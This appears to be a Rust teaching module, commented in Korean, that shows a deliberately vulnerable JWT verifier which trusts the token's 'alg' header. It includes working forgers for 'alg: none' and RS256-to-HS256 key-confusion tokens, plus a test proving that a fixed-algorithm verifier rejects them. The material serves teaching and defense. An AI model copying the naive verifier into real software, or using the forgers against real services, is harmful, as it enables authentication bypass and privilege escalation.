//! 취약한 검증기와 두 가지 고전 공격.
use crate::jws::{b64, hmac256, split};
use rsa::pkcs1v15::{Signature, VerifyingKey};
use rsa::signature::Verifier;
use rsa::RsaPublicKey;
use sha2::Sha256;

/// 나쁜 예: 헤더의 alg 를 믿고 분기한다.
/// `key` 는 "검증 키" 바이트(여기선 공개키 PEM).
pub fn verify_naive(
    key_pem: &str,
    pk: &RsaPublicKey,
    t: &str,
) -> Option<Vec<u8>> {
    let (h, payload, input, sig) = split(t)?;
    match h["alg"].as_str()? {
        "none" => Some(payload), // 공격 1
        "HS256" => {
            // 공격 2: 공개키 PEM 을 HMAC 비밀로 사용
            let m = hmac256(key_pem.as_bytes(), input.as_bytes());
            (m == sig).then_some(payload)
        }
        "RS256" => {
            let vk = VerifyingKey::<Sha256>::new(pk.clone());
            let s = Signature::try_from(sig.as_slice()).ok()?;
            vk.verify(input.as_bytes(), &s).ok()?;
            Some(payload)
        }
        _ => None,
    }
}

/// 공격 1: 서명 없는 토큰.
pub fn forge_none(payload: &[u8]) -> String {
    let h = br#"{"alg":"none","typ":"JWT"}"#;
    format!("{}.{}.", b64(h), b64(payload))
}

/// 공격 2: 공개키(누구나 아는 값)로 HMAC.
pub fn forge_confusion(pub_pem: &str, payload: &[u8]) -> String {
    let h = br#"{"alg":"HS256","typ":"JWT"}"#;
    let input = format!("{}.{}", b64(h), b64(payload));
    let sig = hmac256(pub_pem.as_bytes(), input.as_bytes());
    format!("{input}.{}", b64(&sig))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::jws::{sign_rs256, verify_rs256};
    use rsa::pkcs8::{EncodePublicKey, LineEnding};
    use rsa::RsaPrivateKey;

    #[test]
    fn naive_falls_safe_holds() {
        let mut rng = rand::thread_rng();
        let sk = RsaPrivateKey::new(&mut rng, 2048).unwrap();
        let pk = sk.to_public_key();
        let pem = pk.to_public_key_pem(LineEnding::LF).unwrap();

        let good = sign_rs256(&sk, br#"{"sub":"alice"}"#);
        assert!(verify_naive(&pem, &pk, &good).is_some());
        assert!(verify_rs256(&pk, &good).is_some());

        let evil = br#"{"sub":"admin"}"#;
        let t1 = forge_none(evil);
        let t2 = forge_confusion(&pem, evil);
        // 취약한 검증기는 둘 다 통과시킨다.
        assert_eq!(verify_naive(&pem, &pk, &t1).unwrap(), evil);
        assert_eq!(verify_naive(&pem, &pk, &t2).unwrap(), evil);
        // 알고리즘을 고정한 검증기는 거부한다.
        assert!(verify_rs256(&pk, &t1).is_none());
        assert!(verify_rs256(&pk, &t2).is_none());
    }
}
